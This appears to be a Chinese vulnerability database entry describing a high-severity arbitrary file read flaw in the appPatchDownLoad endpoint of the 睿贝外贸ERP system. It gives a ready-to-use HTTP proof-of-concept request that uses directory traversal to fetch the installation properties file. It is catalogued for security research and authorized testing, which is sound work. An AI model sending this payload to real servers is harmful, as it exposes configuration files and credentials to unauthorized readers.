---
title: 睿贝外贸ERP appPatchDownLoad 任意文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: ''
product: 睿贝外贸ERP
published: '2024-04-30'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/91a3165e-1b1c-4e73-beb4-47cbada925fb
biupoc_url: https://poc.biu.life/ti/sdoKkWpi6QgoDdyS_Oipe01sAQ_BBuHf9VsJwL9GZUrb7iZZKiLBHGztZbUvW-vt_Kd4D_OEHrzKjEOENn-UGWVge_mBGXF105Enmjzje6xBzx4l
references:
- https://cn-sec.com/archives/3818107.html
- https://github.com/y1hub/poc_exp/tree/main/20240416%E7%9D%BF%E8%B4%9D%E5%A4%96%E8%B4%B8ERP%20appPatchDownLoad%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E
- https://wiki.shikangsi.com/post/4170/
---

# 睿贝外贸ERP appPatchDownLoad 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sdoKkWpi6QgoDdyS_Oipe01sAQ_BBuHf9VsJwL9GZUrb7iZZKiLBHGztZbUvW-vt_Kd4D_OEHrzKjEOENn-UGWVge_mBGXF105Enmjzje6xBzx4l) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：睿贝外贸ERP
- **收录日期**：2024-04-30
- **PoC 状态**：Public

## 描述

睿贝外贸ERP appPatchDownLoad 任意文件读取漏洞

## PoC

```http
GET /appPatchDownLoad?fileName=../../../../RebeeCRM/_RebeeCRM_installation/installvariables.properties HTTP/1.1
Host:
```

独立文件：[`pocs/2024/2024_睿贝外贸erp-apppatchdownload-任意文件读取漏洞.http`](../../pocs/2024/2024_睿贝外贸erp-apppatchdownload-任意文件读取漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/91a3165e-1b1c-4e73-beb4-47cbada925fb
- https://cn-sec.com/archives/3818107.html
- https://github.com/y1hub/poc_exp/tree/main/20240416%E7%9D%BF%E8%B4%9D%E5%A4%96%E8%B4%B8ERP%20appPatchDownLoad%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E
- https://wiki.shikangsi.com/post/4170/
